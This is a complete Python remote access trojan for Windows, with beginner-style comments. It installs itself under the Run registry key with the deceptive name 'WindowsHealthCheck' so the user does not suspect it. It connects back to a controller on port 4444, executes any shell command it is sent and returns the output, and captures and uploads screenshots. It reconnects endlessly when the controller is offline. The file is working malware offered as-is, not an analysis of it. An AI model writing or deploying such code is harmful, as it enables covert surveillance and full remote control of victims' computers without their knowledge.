import socket
import subprocess
import pyautogui
import os
import sys
import winreg  # This allows us to edit Windows settings


# --- ZOMBIE CONFIGURATION ---
def become_zombie():
    # 1. Find the location of this program
    # If we are an .exe, use that path. If we are a script, use the file path.
    if getattr(sys, 'frozen', False):
        app_path = sys.executable
    else:
        app_path = os.path.abspath(__file__)

    try:
        # 2. Open the "Startup" section of the Windows Registry
        # This is the VIP list of apps that start with Windows
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0,
                             winreg.KEY_ALL_ACCESS)

        # 3. Add ourselves to the list
        # We give it a fake name "WindowsHealthCheck" so the user doesn't suspect anything
        winreg.SetValueEx(key, "WindowsHealthCheck", 0, winreg.REG_SZ, app_path)
        winreg.CloseKey(key)
        print("[+] Zombie Mode Activated: Registry key added.")

    except Exception as e:
        print(f"[-] Zombie Mode Failed: {e}")


# --- MAIN RAT CODE ---
TARGET_IP = "127.0.0.1"
TARGET_PORT = 4444

# Activate persistence immediately!
become_zombie()

while True:
    try:
        client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        client_socket.connect((TARGET_IP, TARGET_PORT))
        print("[+] Connected to Server!")

        while True:
            command = client_socket.recv(1024).decode()

            if command.lower() == "exit":
                break

            elif command.lower() == "screenshot":
                try:
                    myscreen = pyautogui.screenshot()
                    myscreen.save("screen.png")
                    with open("screen.png", "rb") as f:
                        image_data = f.read()
                    client_socket.send(f"SIZE {len(image_data)}".encode())
                    client_socket.sendall(image_data)
                    os.remove("screen.png")
                except Exception as e:
                    client_socket.send(f"Error: {e}".encode())

            else:
                output = subprocess.getoutput(command)
                client_socket.send(output.encode())

        client_socket.close()

    except:
        # If connection fails (Server is offline), wait and try again
        # This makes it a TRUE Zombie. It never gives up.
        import time

        time.sleep(5)